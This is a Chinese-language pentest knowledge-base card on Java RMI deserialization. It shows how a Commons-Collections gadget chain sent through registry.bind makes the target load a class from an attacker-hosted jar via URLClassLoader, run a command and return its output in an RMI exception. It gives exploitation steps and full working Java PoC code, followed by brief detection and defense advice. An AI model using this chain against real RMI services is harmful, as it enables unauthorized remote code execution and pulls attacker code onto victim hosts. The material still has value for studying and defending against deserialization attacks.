---
id: web-java-rmi-urlclassloader-remote-jar-exception-echo
title: RMI 反序列化命令回显：CC 链经 URLClassLoader 加载远程 jar，ErrorBaseExec 抛异常把命令输出随 RMI 异常带回
type: scenario
domain: web
path: web/java/rmi
technique: rmi-deserialization-urlclassloader-exception-echo
tags:
- java
- rmi
- deserialization
- urlclassloader
- echo
- command-execution
- commons-collections
- jrmp
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V948
  verified_at: '2026-11-18T03:55:34+08:00'
  notes: '已对照原文核对；12 张图全读：img07 显示 JDK1.7.0_80 下 URLClassLoader 远程 jar 执行 whoami 并经异常 message 回显 ghtwf01，img08 JEP290 REJECTED，img09-11 RegistryImpl_Stub/UnicastRef/LiveRef.read，img12 JRMPListener DGC 回连+计算器，均与卡片一致。反射链、TransformedMap+AnnotationInvocationHandler 投递、e.getCause().getCause().getCause().getMessage() 回显与原文一致。dedup_review 成立：JBoss 卡入口为 JMXInvokerServlet+MarshalledValue/HTTP、先落本地 class 再 file: 加载，本卡为 RMI registry.bind 的 JRMP 异常回传+远程 HTTP jar，仅共享回显原语。原文未给受影响版本，未设 affected_versions。未在本机复现'
url: /docs/web/java/rmi/web-java-rmi-urlclassloader-remote-jar-exception-echo/
draft: false
kb_aliases:
- RMI 命令回显
- RMI 无回显利用
- URLClassLoader 远程 jar 回显
- ErrorBaseExec do_exec
- 异常 message 回显
- bind 反序列化回显
- TransformedMap 反射链回显
---

## 一句话结论

RMI 反序列化执行命令通常没有回显；若目标能访问攻击者的 HTTP 服务，可在 CommonsCollections 链中用 `URLClassLoader` 远程加载一个 jar 里的 `ErrorBaseExec` 类，其 `do_exec` 执行命令后把 stdout 作为 `Exception` 抛出——异常会沿 JRMP 调用返回给发起 `registry.bind` 的客户端，客户端逐层取 cause 的 message 即可拿到命令输出（原文实测 `whoami` 回显成功）。

## 原理

- **RMI 的异常回传**：JRMP 调用中服务端（注册中心）抛出的异常会被序列化后回传给客户端；客户端 `bind/lookup` 调用会把它包装成 `ServerException`/多层 cause。若 gadget 链在服务端抛出的异常 message 里带有命令输出，客户端就能从异常链中读回结果。
- **反射链装配**：用 `InvokerTransformer` 依次调用 `URLClassLoader.getConstructor(URL[].class)` → `newInstance(new URL[]{new URL(<远程jar>)})` → `loadClass("ErrorBaseExec")` → `getMethod("do_exec", String.class)` → `invoke(null, <command>)`，整条链由 `ChainedTransformer` 串联，不需要目标 classpath 提前存在该类。
- **回显类**：`ErrorBaseExec.do_exec(String args)` 用 `Runtime.getRuntime().exec(args)` 执行命令，读取 stdout 拼成字符串后 `throw new Exception(result)`；异常在注册中心反序列化 `bind` 参数时抛出，随 RMI 调用失败返回客户端。
- **包装与投递**：`TransformedMap.decorate(innerMap, null, chain)` + `AnnotationInvocationHandler(Target.class, outerMap)` 生成 `Map` 代理，再包成实现 `Remote` 的动态代理作为 `bind` 的第二个参数；注册中心 `readObject` 时触发 `TransformedMap` 的 transform，执行整条反射链。
- **与 codebase 类加载的区别**：这里不依赖 `java.rmi.server.codebase` 与 SecurityManager 策略，而是攻击者主动用 `URLClassLoader` 从自己的 HTTP 服务拉 jar，利用条件只取决于目标能否出网访问该 URL 以及 JDK 是否允许任意 URLClassLoader（JEP290 过滤器会拦截 `AnnotationInvocationHandler`/`TransformedMap` 这条链，因此需目标未启用或 JDK 较老）。
- **为什么值得单独用**：拿到命令回显后可先做信息收集（whoami/id/ipconfig），不必立刻上反弹 shell；一次 bind 调用即可带回输出，隐蔽且成本低。

## 触发条件

- RMI 注册中心或业务 RMI 服务会把攻击者提供的对象反序列化（如 `bind`/`rebind` 的第二个参数、接收 `Object` 参数的远程方法）。
- 目标 classpath 存在 CommonsCollections 3（`TransformedMap`、`InvokerTransformer`、`ChainedTransformer`）。
- 目标可出站访问攻击者托管的 jar（HTTP/HTTPS），或可用 `file:` 等本地 URL 指向已落地 jar。
- 目标未启用 JEP290 默认注册中心过滤器（8u121/7u131/6u141 起默认拒绝 `AnnotationInvocationHandler` 等类），或过滤器未配置/被绕过。
- 仅限授权测试。

## 利用步骤

1. 编写 `ErrorBaseExec`：执行命令行参数、读取 stdout、`throw new Exception(result)`；`javac` 编译后 `jar` 打包为 `RMIexploit.jar`，放到攻击者 HTTP 根目录。
2. 构造 transformers：`ConstantTransformer(URLClassLoader.class)`、`getConstructor`、`newInstance(new URL[]{new URL("http://<attacker>/RMIexploit.jar")})`、`loadClass("ErrorBaseExec")`、`getMethod("do_exec", String.class)`、`invoke(null, command)`，用 `ChainedTransformer` 串联。
3. `TransformedMap.decorate(innerMap, null, transformedChain)`，再经 `AnnotationInvocationHandler(Target.class, outerMap)` 生成 `Map` 代理。
4. 代理实现 `Remote`，`registry.bind("liming", proxy)` 发送到目标注册中心。
5. 客户端 catch 异常，打印 `e.getCause().getCause().getCause().getMessage()`，即命令输出；把 command 换成 `whoami`、`id`、`net user` 等验证。

## PoC

回显类（最小化）：

```java
import java.io.*;
public class ErrorBaseExec {
    public static void do_exec(String args) throws Exception {
        Process proc = Runtime.getRuntime().exec(args);
        BufferedReader br = new BufferedReader(new InputStreamReader(proc.getInputStream()));
        StringBuffer sb = new StringBuffer();
        String line;
        while ((line = br.readLine()) != null) sb.append(line).append("\n");
        throw new Exception(sb.toString());
    }
}
```

核心链（占位符替换 jar 地址与命令）：

```java
final Transformer[] transformers = new Transformer[] {
    new ConstantTransformer(java.net.URLClassLoader.class),
    new InvokerTransformer("getConstructor", new Class[]{Class[].class},
        new Object[]{new Class[]{java.net.URL[].class}}),
    new InvokerTransformer("newInstance", new Class[]{Object[].class},
        new Object[]{new Object[]{new java.net.URL[]{new java.net.URL("http://<attacker>/RMIexploit.jar")}}}),
    new InvokerTransformer("loadClass", new Class[]{String.class},
        new Object[]{"ErrorBaseExec"}),
    new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class},
        new Object[]{"do_exec", new Class[]{String.class}}),
    new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class},
        new Object[]{null, new String[]{"whoami"}})
};
Transformer chain = new ChainedTransformer(transformers);
Map innerMap = new HashMap(); innerMap.put("value", "value");
Map outerMap = TransformedMap.decorate(innerMap, null, chain);

Constructor<?> ctor = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler")
        .getDeclaredConstructor(Class.class, Map.class);
ctor.setAccessible(true);
InvocationHandler h = (InvocationHandler) ctor.newInstance(Target.class, outerMap);
Remote r = Remote.class.cast(Proxy.newProxyInstance(
        Remote.class.getClassLoader(), new Class[]{Remote.class}, h));
Registry registry = LocateRegistry.getRegistry(ip, port);
registry.bind("liming", r);
```

原文实测：目标 JDK 1.7 环境执行 `whoami`，客户端异常 message 返回用户名（截图可见输出 `ghtwf01`）。原文未在本机复证时给出完整 CC 依赖版本，PoC 依赖目标存在 CommonsCollections 3.x。

## 变体与关联

- **本地 jar 变体**：目标不能出网时，用 `file:` 加载已落地 jar/class，或改用 `TemplatesImpl`、BCEL 等类加载原语。
- **回显通道变体**：异常可经 registry `bind/rebind`、接收 `Object` 参数的远程方法、或 JMXInvoker 的 `MarshalledValue` 回传；无异常回传时改用 DNS/HTTP 带外。
- **关联**：[[web-java-component-jboss-jmxinvoker-local-class-urlclassloader-exception-echo]]（同类 URLClassLoader+异常回显，入口为 JBoss JMXInvokerServlet、用本地文件）；[[web-java-rmi-registry-bind-rebind-deserialization]]（bind/rebind 反序列化入口）；[[web-java-rmi-remote-method-object-param-deserialization]]（Object 参数入口）；[[web-java-classloader-urlclassloader-addurl-uploaded-jar-deser-rce]]（URLClassLoader 加 classpath 的另一种利用）。

## 检测与防御

- **检测**：RMI 进程异常发起 HTTP(S) 下载 `.jar`；`URLClassLoader` 加载非业务包名类（如 `ErrorBaseExec`）；注册中心进程创建 `whoami`/`cmd`/`sh` 子进程；JRMP 响应中携带带命令输出的序列化异常。
- **防御**：升级并启用 JEP290 `jdk.serialFilter` 白名单，拒绝 `AnnotationInvocationHandler`、`TransformedMap` 等链；RMI 端口不暴露不可信网络；移除 commons-collections 等不必要 gadget 依赖；限制 RMI 进程出站 HTTP；RMI 服务改用认证与 TLS。
